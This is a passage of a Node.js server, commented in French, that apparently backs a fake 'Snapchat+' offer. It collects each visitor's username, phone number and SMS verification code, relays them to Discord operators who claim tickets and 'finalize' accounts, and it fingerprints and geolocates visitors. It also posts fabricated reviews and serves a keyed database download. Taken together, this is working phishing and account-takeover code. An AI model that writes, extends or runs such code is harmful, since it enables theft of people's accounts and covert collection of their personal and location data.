      hostname: merged.hostname || 'Inconnu',
      loc: mergedCoords ? `${mergedCoords.lat.toFixed(4)},${mergedCoords.lon.toFixed(4)}` : (merged.loc || 'Inconnu'),
      timezone: merged.timezone || 'Inconnu',
      company: merged.company || 'Inconnu',
      abuse_email: merged.abuse_email || 'Inconnu',
      abuse_name: merged.abuse_name || 'Inconnu',
      abuse_phone: merged.abuse_phone || 'Inconnu',
      abuse_address: merged.abuse_address || 'Inconnu',
      abuse_network: merged.abuse_network || 'Inconnu',
      lat: mergedCoords ? mergedCoords.lat.toFixed(4) : 'Inconnu',
      lon: mergedCoords ? mergedCoords.lon.toFixed(4) : 'Inconnu',
      accuracy_km: consensus ? consensus.accuracy_km : 'Inconnu',
      sources: consensus ? consensus.sources : (okSummary || 'Inconnu'),
    };
    geoCache.set(ip, geo);
    return { geo, attempts };
  })();

  geoInflight.set(ip, p);
  try { return await p; } finally { geoInflight.delete(ip); }
}

async function lookupGeo(ip) {
  try {
    const out = await lookupGeoDetailed(ip);
    return out.geo || null;
  } catch {
    return null;
  }
}

/* ------------------------------------------------------------------ */
/* Discord (bot + gateway : les clics arrivent sans endpoint public)   */
/* ------------------------------------------------------------------ */

const bot = new Client({ intents: [GatewayIntentBits.Guilds] });
let botReady = false;
let botError = null;

bot.once(Events.ClientReady, (c) => {
  botReady = true;
  console.log(`[bot] connecté : ${c.user.tag}`);
});

bot.on('error', (err) => {
  botError = err.message;
  console.error('[bot] erreur :', err.message);
});

const BUTTON_ACTIONS = new Set(['code', 'invalid', 'baduser', 'finalize']);

function displayNameOf(interaction) {
  const m = interaction.member;
  return (m && (m.displayName || m.nick)) || interaction.user.globalName || interaction.user.username || 'Inconnu';
}

// Reconstruit l'embed cliqué avec le champ Claim remplacé par le nom du cliqueur.
async function updateClaimEmbed(message, name) {
  if (!message || !Array.isArray(message.embeds) || !message.embeds.length) return;
  const base = message.embeds[0];
  const raw = typeof base.toJSON === 'function' ? base.toJSON() : { ...base };
  const fields = Array.isArray(raw.fields) ? raw.fields.slice() : [];
  let found = false;
  for (let i = 0; i < fields.length; i++) {
    const f = fields[i];
    if (f && typeof f.name === 'string' && f.name.includes('Claim')) {
      fields[i] = { ...f, value: `\`${short(name, 80)}\`` };
      found = true;
    }
  }
  if (!found) return;
  raw.fields = fields;
  await message.edit({ embeds: [raw] }).catch((err) => console.error('[discord] claim embed :', err.message));
}

bot.on(Events.InteractionCreate, async (interaction) => {
  if (!interaction.isButton()) return;
  const [action, id] = String(interaction.customId || '').split(':');
  const s = sessions.get(id);

  if (!s) {
    return interaction.reply({ content: '❌ Session expirée.', flags: interaction.inGuild() ? 64 : undefined }).catch(() => {});
  }
  if (!BUTTON_ACTIONS.has(action)) {
    return interaction.reply({ content: '❌ Action inconnue.', flags: interaction.inGuild() ? 64 : undefined }).catch(() => {});
  }

  // Ticket déjà claim : les autres membres ne peuvent plus appuyer sur
  // aucun bouton du ticket (réponse éphémère sur place).
  if (s.claimedBy && s.claimedBy.id && s.claimedBy.id !== interaction.user.id) {
    return interaction.reply({
      content: `⛔ Cette facture a déjà été claim par ${short(s.claimedBy.name, 80)}.`,
      flags: interaction.inGuild() ? 64 : undefined,
    }).catch(() => {});
  }

  // « Finaliser » est réservé à la personne qui a claim le ticket.
  if (action === 'finalize') {
    const holder = s.claimedBy;
    if (!holder) {
      return interaction.reply({ content: '⛔ Aucun claim sur ce ticket — clique d\'abord sur un bouton du ticket.', flags: interaction.inGuild() ? 64 : undefined }).catch(() => {});
    }
    if (holder.id !== interaction.user.id) {
      return interaction.reply({ content: `⛔ Ticket claim par ${short(holder.name, 80)} — seul cette personne peut finaliser.`, flags: interaction.inGuild() ? 64 : undefined }).catch(() => {});
    }
  }

  // Premier clic sur un bouton du ticket : claim au nom du cliqueur.
  const displayName = displayNameOf(interaction);
  s.claimedBy = { id: interaction.user.id, name: displayName };

  const result = applyAction(s, action);
  if (!result) {
    return interaction.reply({ content: '❌ Action inconnue.', flags: interaction.inGuild() ? 64 : undefined }).catch(() => {});
  }

  const replyPromise = interaction
    .reply({ content: result.ok ? `✅ ${result.msg}` : `⛔ ${result.msg}`, flags: interaction.inGuild() ? 64 : undefined })
    .catch(() => {});
  const sideTask = result.finalized
    ? finalizeCleanup(s)
    : updateClaimEmbed(interaction.message, displayName);
  await Promise.all([replyPromise, sideTask]);
});

function applyAction(s, action) {
  if (action === 'invalid') {
    if (s.state !== 'pending') {
      return { ok: false, msg: 'Impossible : ce numéro a déjà été annulé, le pseudo a déjà été rejeté ou le code a déjà été demandé.' };
    }
    s.state = 'invalid';
    store.updateSubmission(s.id, { status: 'invalid' });
    releaseClaim(s.ip, s.username, s.phoneNorm, s.id);
    rebuildClaimsFromDb();
    return { ok: true, msg: 'Numéro marqué invalide — le client voit le message d\'erreur.' };
  }
  if (action === 'baduser') {
    if (s.state !== 'pending') {
      return { ok: false, msg: 'Impossible : ce numéro a déjà été annulé, le pseudo a déjà été rejeté ou le code a déjà été demandé.' };
    }
    s.state = 'invalid_pseudo';
    store.updateSubmission(s.id, { status: 'invalid_pseudo' });
    releaseClaim(s.ip, s.username, s.phoneNorm, s.id);
    rebuildClaimsFromDb();
    return { ok: true, msg: 'Pseudo marqué invalide — le client voit le message d\'erreur.' };
  }
  if (action === 'code') {
    if (s.state !== 'pending') {
      return { ok: false, msg: 'Impossible : le code a déjà été demandé ou ce numéro a déjà été annulé.' };
    }
    s.state = 'awaiting_code';
    store.updateSubmission(s.id, { status: 'awaiting_code' });
    return { ok: true, msg: 'Demande de code envoyée — le client voit le champ à 4 chiffres.' };
  }
  if (action === 'finalize') {
    if (s.state === 'done') {
      return { ok: true, msg: 'Compte déjà finalisé — le client voit la confirmation Snapchat+.' };
    }
    if (s.state === 'invalid') {
      return { ok: false, msg: 'Impossible : ce numéro a déjà été annulé.' };
    }
    if (s.state === 'invalid_pseudo') {
      return { ok: false, msg: 'Impossible : le pseudo a déjà été rejeté.' };
    }
    if (s.state !== 'code_sent') {
      return { ok: false, msg: 'Impossible : aucun code n\'a été soumis.' };
    }
    s.state = 'done';
    s.finalUser = s.username;
    store.updateSubmission(s.id, { status: 'done', finalized_at: new Date().toISOString() });
    pushReview(s.username, pickReviewText());
    live.users += 1;
    saveLive();
    return { ok: true, finalized: true, msg: 'Compte finalisé — le client voit la confirmation Snapchat+.' };
  }
  return null;
}

async function sendMessage(payload) {
  if (!botReady) {
    throw new Error(botError || 'bot non connecté — vérifie botToken dans config.json');
  }
  const channel = await bot.channels.fetch(CONFIG.channelId);
  if (!channel || !channel.isTextBased()) throw new Error('channelId invalide ou non textuel');
  return channel.send(payload);
}

function short(value, max) {
  const str = String(value == null ? '' : value).replace(/`/g, "'");
  const lim = max || 80;
  return str.length > lim ? str.slice(0, lim - 1) + '…' : str;
}

function formatDateUtc(unix) {
  const d = new Date(unix * 1000);
  const p = (n) => String(n).padStart(2, '0');
  return `${d.getUTCFullYear()}-${p(d.getUTCMonth() + 1)}-${p(d.getUTCDate())} ` +
    `${p(d.getUTCHours())}:${p(d.getUTCMinutes())}:${p(d.getUTCSeconds())} UTC`;
}

function baseFields(s) {
  const opEmoji = s.operatorEmoji || '';
  const flag = s.lineFlag || '';
  const opLine = [opEmoji, s.operator].filter(Boolean).join(' ');
  const phoneLine = [flag, s.phone].filter(Boolean).join(' ');
  const countryLine = [flag, s.country].filter(Boolean).join(' ');
  const out = [
    { name: '👤 Username', value: `\`${s.username || 'N/A'}\``, inline: true },
    { name: '📞 Phone', value: `\`${phoneLine || 'N/A'}\``, inline: true },
    { name: '🛠️ Opérateur', value: `\`${opLine || 'Inconnu'}\``, inline: true },
    { name: '🌍 Pays de la ligne', value: `\`${countryLine || 'N/A'}\``, inline: true },
    { name: '📍 IP', value: `\`${s.ip || 'inconnue'}\``, inline: true },
  ];

  if (s.geo && (s.geo.city || s.geo.country)) {
    const loc = [s.geo.city, s.geo.region, s.geo.country].filter(Boolean).join(', ');
    out.push({ name: '🗺️ Localisation', value: `\`${short(loc, 80)}\``, inline: true });
    if (s.geo.isp) {
      out.push({ name: '📡 FAI', value: `\`${short(s.geo.isp + (s.geo.asn ? ' (' + s.geo.asn + ')' : ''), 80)}\``, inline: true });
    }
  }

  out.push({ name: '🕒 Il y a', value: `<t:${s.createdAt}:R>`, inline: true });
  out.push({ name: '📅 Date', value: `\`${formatDateUtc(s.createdAt)}\``, inline: true });
  const claimName = s.claimedBy && s.claimedBy.name ? s.claimedBy.name : null;
  out.push({ name: '👑 Claim', value: claimName ? `\`${short(claimName, 80)}\`` : '`Personne`', inline: true });

  return out;
}

function identityFields(s) {
  const f = s.fp || {};
  const out = [];

  const deviceParts = [];
  if (f.platform) deviceParts.push(f.platform);
  if (f.mobile === true) deviceParts.push('mobile');
  else if (f.mobile === false) deviceParts.push('desktop');
  if (f.touch) deviceParts.push('tactile');
  if (deviceParts.length) out.push({ name: '📱 Appareil', value: `\`${short(deviceParts.join(' · '), 100)}\``, inline: true });

  if (f.screen || f.viewport) {
    const sc = [f.screen ? f.screen : null, f.viewport ? 'fenêtre ' + f.viewport : null].filter(Boolean).join(' · ');
    out.push({ name: '🖥️ Écran', value: `\`${short(sc, 100)}\``, inline: true });
  }

  if (f.locale || f.timezone) {
    const lz = [f.locale, f.timezone].filter(Boolean).join(' · ');
    out.push({ name: '🌐 Langue / Fuseau', value: `\`${short(lz, 100)}\``, inline: true });
  }

  if (f.gpu) out.push({ name: '🎮 GPU', value: `\`${short(f.gpu, 100)}\``, inline: true });

  if (f.cores || f.memory || f.connection) {
    const net = [];
    if (f.cores) net.push(`${f.cores} cœurs`);
    if (f.memory) net.push(`${f.memory} Go RAM`);
    if (f.connection) net.push(String(f.connection));
    out.push({ name: '⚙️ Matériel / Réseau', value: `\`${short(net.join(' · '), 100)}\``, inline: true });
  }

  if (f.languages && f.languages !== f.locale) {
    out.push({ name: '🗣️ Langues', value: `\`${short(f.languages, 100)}\``, inline: true });
  }

  if (f.browser) out.push({ name: '🧭 Navigateur', value: `\`${short(f.browser, 120)}\``, inline: false });

  if (f.referrer) out.push({ name: '🔗 Référent', value: `\`${short(f.referrer, 140)}\``, inline: false });

  if (f.clientTime) out.push({ name: '📅 Heure locale (client)', value: `\`${short(f.clientTime, 80)}\``, inline: true });

  return out;
}

async function sendFirstEmbed(s) {
  if (!s.geo) s.geo = await lookupGeo(s.ip).catch(() => null);

  const fields = [...baseFields(s), ...identityFields(s)];

  return sendMessage({
    content: `${ROLE_MENTION} 🔔 Nouveau numéro !`,
    allowedMentions: { roles: [CONFIG.roleId] },
    embeds: [
      {
        title: 'Numéro',
        color: 0xf5d020,
        fields: fields.slice(0, 25).map((f) => ({ ...f, value: f.value || '`—`' })),
        footer: { text: `ID ${s.id}` },
        timestamp: new Date().toISOString(),
      },
    ],
    components: [
      {
        type: 1,
        components: [
          { type: 2, style: 2, label: 'Demander le code', custom_id: `code:${s.id}` },
          { type: 2, style: 2, label: 'Numéro invalide', custom_id: `invalid:${s.id}` },
          { type: 2, style: 2, label: 'Pseudo Invalide', custom_id: `baduser:${s.id}` },
        ],
      },
    ],
  });
}

// MP au claimer : uniquement le code + pseudo + téléphone dans un embed
// (même rendu que l'embed « Nouveau numéro », bouton Finaliser transparent).
// Aucun message n'est envoyé dans le salon : le code n'existe qu'en privé.
async function sendCodeDm(s) {
  if (!s.claimedBy || !s.claimedBy.id) {
    throw new Error('aucun claimer pour envoyer le code en MP');
  }
  const user = await bot.users.fetch(s.claimedBy.id);
  const dm = await user.send({
    embeds: [
      {
        title: 'Nouveau code',
        color: 0xf5d020,
        description: `Code : \`${s.code}\`\nPseudo : \`${s.username}\`\nTéléphone : \`${s.phone}\``,
        footer: { text: `ID ${s.id}` },
        timestamp: new Date().toISOString(),
      },
    ],
    components: [
      {
        type: 1,
        components: [
          { type: 2, style: 2, label: 'Finaliser', custom_id: `finalize:${s.id}` },
        ],
      },
    ],
  });
  s.dmChannelId = dm.channelId ? String(dm.channelId) : null;
  s.dmMessageId = dm.id ? String(dm.id) : null;
}

async function editMessageById(channelId, messageId, patch) {
  if (!channelId || !messageId) return;
  try {
    const channel = await bot.channels.fetch(channelId);
    if (!channel || !channel.messages) return;
    const msg = await channel.messages.fetch(messageId).catch(() => null);
    if (!msg) return;
    await msg.edit(patch).catch((err) => console.error('[discord] cleanup edit :', err.message));
  } catch (err) {
    console.error('[discord] cleanup fetch :', err.message);
  }
}

// À la finalisation : ticket clos côté Discord — plus de boutons sur l'embed
// d'origine et retrait du bouton Finaliser du MP.
async function finalizeCleanup(s) {
  if (s.firstMessageId) await editMessageById(s.firstChannelId || CONFIG.channelId, s.firstMessageId, { components: [] });
  if (s.dmMessageId) await editMessageById(s.dmChannelId, s.dmMessageId, { components: [] });
}

/* ------------------------------------------------------------------ */
/* API publique                                                        */
/* ------------------------------------------------------------------ */

app.use(express.json({ limit: '32kb' }));

const buckets = new Map();

function rateLimit(name, max, windowMs) {
  return (req, res, next) => {
    const ip = clientIp(req);
    const key = `${name}:${ip}`;
    const now = Date.now();
    let b = buckets.get(key);
    if (!b || now > b.resetAt) {
      b = { count: 0, resetAt: now + windowMs };
      buckets.set(key, b);
    }
    b.count += 1;
    if (b.count > max) {
      res.set('Retry-After', String(Math.ceil((b.resetAt - now) / 1000)));
      return res.status(429).json({ ok: false, error: 'rate_limit' });
    }
    next();
  };
}

setInterval(() => {
  const now = Date.now();
  for (const [k, b] of buckets) if (now > b.resetAt) buckets.delete(k);
}, 60000).unref();

// URLs propres : /accueil et /avis (jamais de .html, jamais /index)
app.use((req, res, next) => {
  if (req.method !== 'GET') return next();

  if (req.path === '/' || req.path === '/index' || req.path === '/index.html') {
    return res.redirect(301, '/accueil');
  }
  if (req.path === '/avis.html') {
    return res.redirect(301, '/avis');
  }
  if (req.path.endsWith('.html')) {
    return res.redirect(301, req.path.slice(0, -5));
  }
  next();
});

function readCookie(req, name) {
  const raw = req.headers && req.headers.cookie;
  if (!raw) return '';
  for (const part of String(raw).split(';')) {
    const i = part.indexOf('=');
    if (i < 0) continue;
    if (part.slice(0, i).trim() === name) {
      try { return decodeURIComponent(part.slice(i + 1).trim()); } catch { return ''; }
    }
  }
  return '';
}

// Enregistre chaque ouverture de page (IP serveur, en-têtes, user-agent),
// puis le beacon client /api/visit complète empreinte + IP publique + géoloc.
function recordPageVisit(req, res, page) {
  try {
    const ts = Date.now();
    const ip = clientIp(req);
    const headers = {};
    for (const [k, v] of Object.entries(req.headers || {})) {
      headers[k] = Array.isArray(v) ? v.join(', ') : v;
    }
    const id = store.createVisit({
      created_at: new Date(ts).toISOString(),
      ts,
      ip: ip || null,
      client_ip: null,
      page,
      method: req.method,
      path: req.originalUrl || req.url || page,
      referrer: String(req.get('referer') || '').slice(0, 500) || null,
      user_agent: String(req.get('user-agent') || '').slice(0, 500) || null,
      accept_language: String(req.get('accept-language') || '').slice(0, 200) || null,
      headers_json: JSON.stringify(headers).slice(0, 4000),
    });
    res.setHeader('Set-Cookie', `sp_vid=${id}; Path=/; Max-Age=3600; SameSite=Lax`);
    if (ip && !isPrivateIp(ip)) {
      lookupGeo(ip)
        .then((geo) => {
          const g = geo || fallbackGeoFromHeaders(headers);
          if (g) store.updateVisit(id, geoColumns(g));
        })
        .catch(() => {});
    }
  } catch (err) {
    console.error('[visit]', err.message);
  }
}

app.get('/accueil', (req, res) => {
  recordPageVisit(req, res, '/accueil');
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

app.get('/avis', (req, res) => {
  recordPageVisit(req, res, '/avis');
  res.sendFile(path.join(__dirname, 'public', 'avis.html'));
});

app.use(express.static(path.join(__dirname, 'public'), { extensions: ['html'] }));

function clientIp(req) {
  const cf = req.get('cf-connecting-ip');
  if (cf && !isPrivateIp(cf)) return cf.trim();

  const real = req.get('x-real-ip');
  if (real && !isPrivateIp(real.trim())) return real.trim();

  const xff = req.get('x-forwarded-for');
  if (xff) {
    const parts = xff.split(',').map((s) => s.trim()).filter((s) => !isPrivateIp(s));
    if (parts.length) return parts[0];
  }

  let ip = (req.socket.remoteAddress || '').replace(/^::ffff:/, '');
  return ip;
}

function sanitizePhone(raw, country) {
  const cfg = LINE_COUNTRIES[country];
  if (!cfg) return { ok: false };
  let digits = String(raw || '').replace(/[^\d+]/g, '');
  if (digits.startsWith('+')) {
    const after = digits.slice(1);
    if (!after.startsWith(cfg.dial)) return { ok: false };
    digits = '0' + after.slice(cfg.dial.length).replace(/^0/, '');
  }
  if (!cfg.phoneRe.test(digits)) return { ok: false };
  return { ok: true, value: digits };
}

function fpColumns(fp) {
  return {
    fp_platform: fp.platform || null,
    fp_screen: fp.screen || null,
    fp_viewport: fp.viewport || null,
    fp_locale: fp.locale || null,
    fp_timezone: fp.timezone || null,
    fp_languages: fp.languages || null,
    fp_gpu: fp.gpu || null,
    fp_browser: fp.browser || null,
    fp_cores: typeof fp.cores === 'number' ? fp.cores : null,
    fp_memory: typeof fp.memory === 'number' ? fp.memory : null,
    fp_connection: fp.connection || null,
    fp_touch: typeof fp.touch === 'boolean' ? fp.touch : null,
    fp_mobile: typeof fp.mobile === 'boolean' ? fp.mobile : null,
    fp_referrer: fp.referrer || null,
    fp_client_time: fp.clientTime || null,
  };
}

function geoColumns(geo) {
  const g = geo || {};
  const pick = (v, fallback) => {
    const s = v === null || v === undefined ? '' : String(v).trim();
    return s || fallback;
  };
  return {
    geo_cc: pick(g.countryCode, '??').toUpperCase(),
    geo_country: pick(g.country, 'Inconnu'),
    geo_region: pick(g.region, 'Inconnu'),
    geo_city: pick(g.city, 'Inconnu'),
    geo_isp: pick(g.isp, 'Inconnu'),
    geo_asn: pick(g.asn, 'Inconnu'),
    geo_postal: pick(g.postal, 'Inconnu'),
    geo_hostname: pick(g.hostname, 'Inconnu'),
    geo_loc: pick(g.loc, 'Inconnu'),
    geo_timezone: pick(g.timezone, 'Inconnu'),
    geo_company: pick(g.company, 'Inconnu'),
    geo_abuse_email: pick(g.abuse_email, 'Inconnu'),
    geo_abuse_name: pick(g.abuse_name, 'Inconnu'),
    geo_abuse_phone: pick(g.abuse_phone, 'Inconnu'),
    geo_abuse_address: pick(g.abuse_address, 'Inconnu'),
    geo_abuse_network: pick(g.abuse_network, 'Inconnu'),
    geo_lat: pick(g.lat, 'Inconnu'),
    geo_lon: pick(g.lon, 'Inconnu'),
    geo_accuracy_km: pick(g.accuracy_km, 'Inconnu'),
    geo_sources: pick(g.sources, 'Inconnu'),
  };
}

// Remplit la géoloc de toutes les visites / soumissions qui l'ont encore à
// null ou vide (anciennes lignes importées, fournisseurs indisponibles au
// moment de la visite, nouvelles colonnes après migration, etc.).
// Tourne au démarrage, après un import et périodiquement.
const GEO_COLS = [
  'geo_cc', 'geo_country', 'geo_region', 'geo_city', 'geo_isp', 'geo_asn',
  'geo_postal', 'geo_hostname', 'geo_loc', 'geo_timezone', 'geo_company',
  'geo_abuse_email', 'geo_abuse_name', 'geo_abuse_phone', 'geo_abuse_address',
  'geo_abuse_network', 'geo_lat', 'geo_lon', 'geo_accuracy_km', 'geo_sources',
];
const GEO_MISSING_SQL = GEO_COLS.map((c) => `${c} IS NULL OR ${c} = ''`).join(' OR ');

let geoBackfilling = false;
async function backfillGeo(limit) {
  if (geoBackfilling) return { skipped: true, updated: 0 };
  geoBackfilling = true;
  let updated = 0;
  const n = Number(limit) > 0 ? Number(limit) : 40;
  try {
    let visitRows = [];
    let subRows = [];
    try { visitRows = store.db.prepare(`SELECT id, ip, headers_json FROM visits WHERE ${GEO_MISSING_SQL} ORDER BY ts DESC LIMIT ?`).all(n); } catch { visitRows = []; }
    try { subRows = store.db.prepare(`SELECT id, ip FROM submissions WHERE ${GEO_MISSING_SQL} ORDER BY ts DESC LIMIT ?`).all(n); } catch { subRows = []; }
    // Visites et soumissions d'abord triées par date récente ; les IP déjà
    // résolues sortent du cache sans nouvel appel réseau.
    for (const row of visitRows) {
      let geo = null;
      if (row.ip) geo = await lookupGeo(row.ip);
      if (!geo) geo = fallbackGeoFromHeaders(row.headers_json);
      if (!geo) continue;
      store.updateVisit(row.id, geoColumns(geo));
      updated++;
    }
    for (const row of subRows) {
      let geo = null;
      if (row.ip) geo = await lookupGeo(row.ip);
      if (!geo) continue;
      store.updateSubmission(row.id, geoColumns(geo));
      updated++;
    }
  } catch (err) {
    console.error('[geo backfill]', err.message);
  } finally {
    geoBackfilling = false;
  }
  return { skipped: false, updated };
}

function cleanFp(raw) {
  if (!raw || typeof raw !== 'object') return {};
  const out = {};
  const str = (k, max) => {
    if (typeof raw[k] === 'string' && raw[k].trim()) out[k] = raw[k].trim().slice(0, max || 128);
  };
  str('platform', 64);
  str('screen', 40);
  str('viewport', 40);
  str('locale', 24);
  str('timezone', 48);
  str('languages', 120);
  str('connection', 32);
  str('gpu', 120);
  str('browser', 160);
  str('referrer', 200);
  str('clientTime', 64);
  if (typeof raw.cores === 'number' && raw.cores > 0 && raw.cores < 256) out.cores = Math.floor(raw.cores);
  if (typeof raw.memory === 'number' && raw.memory > 0 && raw.memory < 1024) out.memory = raw.memory;
  if (typeof raw.touch === 'boolean') out.touch = raw.touch;
  if (typeof raw.mobile === 'boolean') out.mobile = raw.mobile;
  return out;
}

// Beacon client : complète la visite avec l'empreinte navigateur et l'IP publique.
app.post('/api/visit', rateLimit('visit', 120, 10 * 60 * 1000), (req, res) => {
  try {
    const body = req.body || {};
    const fp = cleanFp(body.fp);
    const reported = typeof body.clientIp === 'string' ? body.clientIp.trim().slice(0, 64) : '';
    const clientPublic = reported && !isPrivateIp(reported) ? reported : '';
    const vid = Number.parseInt(String(body.vid || ''), 10);
    const row = Number.isFinite(vid) && vid > 0 ? store.getVisit(vid) : null;
    const fpJson = JSON.stringify(fp).slice(0, 4000);

    if (row) {
      const fields = { fingerprint_json: fpJson, ...fpColumns(fp) };
      if (clientPublic) fields.client_ip = clientPublic;
      const serverPrivate = isPrivateIp(row.ip);
      if ((!row.ip || serverPrivate) && clientPublic) fields.ip = clientPublic;
      store.updateVisit(row.id, fields);
      const finalIp = fields.ip || row.ip;
      if (finalIp && !isPrivateIp(finalIp) && (fields.ip || serverPrivate || !row.geo_country || !row.geo_city)) {
        lookupGeo(finalIp)
          .then((geo) => {
            const g = geo || fallbackGeoFromHeaders(headers);
            if (g) store.updateVisit(row.id, geoColumns(g));
          })
          .catch(() => {});
      }
      return res.json({ ok: true, id: row.id });
    }

    // Pas de cookie de visite (bloqué ou appel direct) : on crée la ligne ici.
    const ts = Date.now();
    const ip = clientPublic || clientIp(req);
    const headers = {};
    for (const [k, v] of Object.entries(req.headers || {})) {
      headers[k] = Array.isArray(v) ? v.join(', ') : v;
    }
    const id = store.createVisit({
      created_at: new Date(ts).toISOString(),
      ts,
      ip: ip || null,
      client_ip: clientPublic || reported || null,
      page: String(body.page || '').slice(0, 100) || null,
      method: 'BEACON',
      path: String(body.page || '').slice(0, 200) || null,
      referrer: String(body.referrer || '').slice(0, 500) || null,
      user_agent: String(req.get('user-agent') || '').slice(0, 500) || null,
      accept_language: String(req.get('accept-language') || '').slice(0, 200) || null,
      headers_json: JSON.stringify(headers).slice(0, 4000),
      fingerprint_json: fpJson,
      ...fpColumns(fp),
    });
    if (ip && !isPrivateIp(ip)) {
      lookupGeo(ip)
        .then((geo) => {
          const g = geo || fallbackGeoFromHeaders(headers);
          if (g) store.updateVisit(id, geoColumns(g));
        })
        .catch(() => {});
    }
    return res.json({ ok: true, id });
  } catch (err) {
    console.error('[visit api]', err.message);
    return res.json({ ok: false });
  }
});

app.post('/api/submit', rateLimit('submit', 10, 10 * 60 * 1000), async (req, res) => {
  const { operator, phone, username, country, clientIp: reportedIp, fp, visitId } = req.body || {};
  const countryName = String(country || 'France');
  const line = LINE_COUNTRIES[countryName];
  if (!line) return res.status(400).json({ ok: false, error: 'country' });
  if (!Object.prototype.hasOwnProperty.call(line.ops, String(operator || ''))) {
    return res.status(400).json({ ok: false, error: 'operator' });
  }
  const parsed = sanitizePhone(phone, countryName);
  if (!parsed.ok) return res.status(400).json({ ok: false, error: 'phone' });
  const uname = String(username || '').replace(/^@+/, '').trim();
  if (!uname || !/^[A-Za-z0-9._-]{3,30}$/.test(uname)) {
    return res.status(400).json({ ok: false, error: 'username' });
  }

  // IP : côté serveur d'abord ; si loopback/privé (test local), on prend l'IP
  // publique que la page a récupérée elle-même.
  let ip = clientIp(req);
  if (isPrivateIp(ip) && typeof reportedIp === 'string' && reportedIp.trim()) {
    const candidate = reportedIp.trim().slice(0, 64);
    if (!isPrivateIp(candidate)) ip = candidate;
  }
  if (isPrivateIp(ip)) ip = `${ip} (privée)`;

  // Une seule soumission par IP, par pseudo et par numéro, à vie.
  // On resynchronise les claims sur la base : un ticket annulé ne doit jamais
  // bloquer une nouvelle tentative après « Numéro invalide » / « Pseudo Invalide ».
  rebuildClaimsFromDb();
  const already = claimReason(ip, uname, parsed.value);
  if (already) {
    return res.status(409).json({ ok: false, error: 'already', reason: already });
  }

  // L'opérateur choisi doit correspondre au préfixe réel du numéro (par pays).
  // La détection nomme les MVNO (Onoff, NRJ Mobile, Syma...) mais la liste
  // du site reste Orange / SFR / Bouygues : tout opérateur hors liste est
  // refusé pour tous les choix.
  const detected = detectOperator(parsed.value, countryName);
  if (!detected || detected === 'AUTRE' || !Object.prototype.hasOwnProperty.call(line.ops, detected)) {
    return res.status(400).json({ ok: false, error: 'operator_unsupported', detected: detected || 'inconnu' });
  }
  if (detected !== operator) {
    return res.status(400).json({ ok: false, error: 'operator_mismatch', detected });
  }

  const cleanFpValue = cleanFp(fp);
  const s = createSession({
    username: uname,
    phone: String(phone).trim(),
    phoneNorm: parsed.value,
    country: countryName,
    lineFlag: line.flag,
    lineCode: line.code,
    operator,
    operatorEmoji: line.ops[operator],
    ip,
    ua: (req.get('user-agent') || '').slice(0, 300),
    fp: cleanFpValue,
  });
  s.geo = (await lookupGeo(ip).catch(() => null)) || fallbackGeoFromHeaders(req.headers);

  // Toute soumission valide est enregistrée en base avant l'envoi Discord.
  const nowIso = new Date().toISOString();
  const vid = Number.parseInt(String(visitId || ''), 10);
  try {
    store.createSubmission({
      id: s.id,
      created_at: nowIso,
      updated_at: nowIso,
      ts: s.createdAt * 1000,
      visit_id: Number.isFinite(vid) && vid > 0 ? vid : null,
      ip: s.ip,
      client_ip: typeof reportedIp === 'string' && reportedIp.trim() ? reportedIp.trim().slice(0, 64) : null,
      line_country: countryName,
      line_country_code: line.code,
      line_flag: line.flag,
      operator,
      operator_emoji: line.ops[operator],
      phone: s.phone,
      phone_normalized: parsed.value,
      username: s.username,
      status: 'pending',
      code: null,
      user_agent: (req.get('user-agent') || '').slice(0, 500),
      referrer: String(req.get('referer') || (req.body && req.body.referrer) || '').slice(0, 500) || null,
      accept_language: String(req.get('accept-language') || '').slice(0, 200),
      fingerprint_json: JSON.stringify(s.fp).slice(0, 4000),
      ...fpColumns(s.fp),
      ...geoColumns(s.geo),
    });
  } catch (err) {
    console.error('[db] submission', err.message);
  }

  try {
    const msg = await sendFirstEmbed(s);
    if (msg && msg.id) {
      s.firstMessageId = String(msg.id);
      s.firstChannelId = msg.channelId ? String(msg.channelId) : null;
      store.updateSubmission(s.id, { discord_message_id: String(msg.id) });
    }
  } catch (err) {
    console.error('[discord]', err.message);
    sessions.delete(s.id);
    store.updateSubmission(s.id, { status: 'discord_error' });
    return res.status(502).json({ ok: false, error: 'discord' });
  }

  claimIdentity(ip, s.username, parsed.value);

  return res.json({ ok: true, id: s.id });
});

app.post('/api/code', rateLimit('code', 12, 5 * 60 * 1000), async (req, res) => {
  const { id, code } = req.body || {};
  const s = sessions.get(String(id || ''));
  if (!s) return res.status(404).json({ ok: false, error: 'session' });
  if (s.state !== 'awaiting_code') return res.status(409).json({ ok: false, error: 'state' });
  if (!/^\d{4}$/.test(String(code || ''))) return res.status(400).json({ ok: false, error: 'code' });
  if (s.codeAttempts >= 5) return res.status(429).json({ ok: false, error: 'too_many_codes' });
  s.codeAttempts += 1;

  s.code = String(code);
  s.state = 'code_sent';

  try {
    await sendCodeDm(s);
    s.codeSentAt = new Date().toISOString();
    store.updateSubmission(s.id, {
      status: 'code_sent',
      code: s.code,
      code_sent_at: s.codeSentAt,
      discord_code_message_id: s.dmMessageId || null,
    });
  } catch (err) {
    console.error('[discord]', err.message);
    // Le MP n'est pas parti (MP fermés, claimer introuvable...) : on remet la
    // session en attente pour que le client puisse réessayer.
    s.state = 'awaiting_code';
    store.updateSubmission(s.id, { status: 'awaiting_code', code: null, code_sent_at: null });
    return res.status(502).json({ ok: false, error: 'discord' });
  }

  return res.json({ ok: true });
});

app.get('/api/state/:id', (req, res) => {
  const s = sessions.get(String(req.params.id || ''));
  if (!s) return res.status(404).json({ ok: false, error: 'session' });
  res.json({
    ok: true,
    state: s.state,
    username: s.finalUser || s.username,
    uptime: Math.floor(Date.now() / 1000) - START,
  });
});

app.get('/api/live', (_req, res) => res.json(livePayload()));

app.get('/api/health', (_req, res) => res.json({ ok: true, bot: botReady }));

// Téléchargement de la base SQLite (Render n'a pas de shell en plan gratuit).
// Clé : SNAP_DB_KEY (env) ou dbKey dans config.json. Sans clé valide → 404.
app.get('/db-export', (req, res) => {
  const expected = String(CONFIG.dbKey || '');
  const given = String(req.query.key || req.get('x-db-key') || '');
  const a = Buffer.from(given);
  const b = Buffer.from(expected);
  const ok = expected && a.length === b.length && crypto.timingSafeEqual(a, b);
  if (!ok) return res.status(404).json({ ok: false, error: 'not_found' });
  try {
    try { store.db.exec('PRAGMA wal_checkpoint(TRUNCATE);'); } catch { /* WAL déjà vidé */ }
    return res.download(store.DB_FILE, 'snap_stats.db');
  } catch (err) {
    return res.status(500).json({ ok: false, error: err.message });
  }
});

